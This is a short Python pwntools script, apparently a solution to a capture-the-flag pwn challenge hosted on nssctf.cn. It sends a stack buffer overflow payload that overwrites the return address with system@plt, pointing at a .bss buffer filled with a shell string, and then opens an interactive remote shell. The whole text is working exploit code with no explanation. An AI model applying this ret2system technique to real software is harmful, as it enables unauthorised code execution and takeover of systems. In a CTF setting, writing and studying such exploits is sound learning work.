from pwn import *

p = remote('node5.anna.nssctf.cn', '23322')

p.sendline(b'bin/sh')
system_plt = 0x080483D0
buf_bss = 0x0804A080

payload = flat(b'a' * (28 + 4), p32(system_plt), p32(1234), p32(buf_bss))

p.sendline(payload)
p.interactive()